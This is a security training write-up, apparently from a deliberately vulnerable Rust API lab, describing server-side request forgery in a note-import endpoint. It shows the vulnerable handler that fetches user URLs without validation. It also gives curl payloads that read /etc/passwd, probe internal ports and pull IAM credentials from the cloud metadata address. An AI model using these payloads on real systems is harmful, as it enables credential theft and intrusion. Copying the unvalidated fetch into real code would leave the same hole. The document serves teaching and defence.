# V07 — Server-Side Request Forgery (SSRF)

| Field              | Value                                     |
|--------------------|-------------------------------------------|
| **ID**             | V07                                       |
| **Title**          | Server-Side Request Forgery via Note Import |
| **OWASP Mapping**  | API7:2023 — Server Side Request Forgery   |
| **Affected Endpoint(s)** | `POST /notes/import`                |
| **Severity**       | High (CVSS 8.6)                           |

---

## Description

The `POST /notes/import` endpoint accepts a user-supplied URL and fetches its
content server-side using `reqwest::get()` with **zero validation**. The server
acts as an open proxy: an attacker can force it to make HTTP requests to
arbitrary destinations, including internal services, cloud metadata endpoints,
and local resources.

Because the API server typically runs inside a private network (VPC, Kubernetes
cluster, Docker bridge), the attacker gains access to hosts and services that
are unreachable from the public internet.

---

## Vulnerable Code Pattern

```rust
// crates/api-vulnerable/src/handlers/notes.rs

use axum::{extract::State, Json};
use reqwest;

/// Import a note from an external URL — NO URL VALIDATION
pub async fn import_note(
    State(pool): State<PgPool>,
    claims: Claims,
    Json(req): Json<NoteImportRequest>,   // { "url": "..." }
) -> Result<Json<NoteResponse>, AppError> {
    // ⚠️ VULNERABILITY: url is used directly — no scheme, host, or IP check
    let body = reqwest::get(&req.url)
        .await
        .map_err(|e| AppError::BadRequest(e.to_string()))?
        .text()
        .await
        .map_err(|e| AppError::Internal(e.to_string()))?;

    let note = sqlx::query_as!(
        Note,
        r#"INSERT INTO notes (owner_id, title, body)
           VALUES ($1, 'Imported Note', $2)
           RETURNING *"#,
        claims.sub,
        body
    )
    .fetch_one(&pool)
    .await?;

    Ok(Json(NoteResponse::from(note)))
}
```

Key issues:
- No URL scheme restriction (allows `file://`, `gopher://`, `dict://`, etc.)
- No DNS resolution check (internal/private IPs are reachable)
- No blocklist for `169.254.169.254`, `127.0.0.1`, `10.x`, `172.16-31.x`, `192.168.x`
- No response size limit — server can be used to exfiltrate large internal resources
- No timeout — a slow-responding internal target can tie up the worker

---

## Exploitation Steps

1. **Authenticate** as any valid user and obtain a JWT.

2. **Probe the cloud metadata service** (AWS IMDSv1):
   ```bash
   curl -s http://localhost:8080/notes/import \
     -H "Authorization: Bearer $TOKEN" \
     -H "Content-Type: application/json" \
     -d '{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'
   ```

3. **Read local files** via the `file://` scheme:
   ```bash
   curl -s http://localhost:8080/notes/import \
     -H "Authorization: Bearer $TOKEN" \
     -H "Content-Type: application/json" \
     -d '{"url": "file:///etc/passwd"}'
   ```

4. **Scan internal services** by iterating over private IPs/ports:
   ```bash
   curl -s http://localhost:8080/notes/import \
     -H "Authorization: Bearer $TOKEN" \
     -H "Content-Type: application/json" \
     -d '{"url": "http://localhost:5432"}'
   ```

5. **Exfiltrate cloud credentials** (if AWS):
   ```bash
   curl -s http://localhost:8080/notes/import \
     -H "Authorization: Bearer $TOKEN" \
     -H "Content-Type: application/json" \
     -d '{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/my-role"}'
   ```

---

## Expected PoC Output

```json
{
  "id": "a1b2c3d4-...",
  "owner_id": "...",
  "title": "Imported Note",
  "body": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:...",
  "created_at": "2026-01-15T10:00:00Z",
  "updated_at": "2026-01-15T10:00:00Z"
}
```

The `body` field contains the full contents of `/etc/passwd` (or cloud
credentials, internal API responses, etc.) — stored as a note in the
attacker's account.

---

## Root Cause Analysis

The handler treats the user-supplied URL as trusted input and passes it
directly to `reqwest::get()`. There is:

1. **No input validation** — any scheme, host, and port are accepted.
2. **No network-level filtering** — the application has full network access to
   internal services.
3. **No egress policy** — the server can reach any destination, including cloud
   metadata endpoints and the local filesystem.

---

## Impact

| Impact Area         | Detail                                                |
|---------------------|-------------------------------------------------------|
| **Confidentiality** | Read internal files, cloud credentials, DB connection strings |
| **Internal Recon**  | Port-scan the private network from the server's perspective |
| **Lateral Movement**| Access internal APIs (admin dashboards, databases, caches) |
| **Cloud Takeover**  | Steal IAM credentials from metadata service           |
| **Data Exfiltration**| Retrieved data is stored in the attacker's notes     |

---

## Fix Reference

→ [F07 — SSRF Fix](../06-fixes/F07-ssrf-fix.md)

---

## Exploit Script Reference

→ `scripts/exploits/e07_ssrf.py`
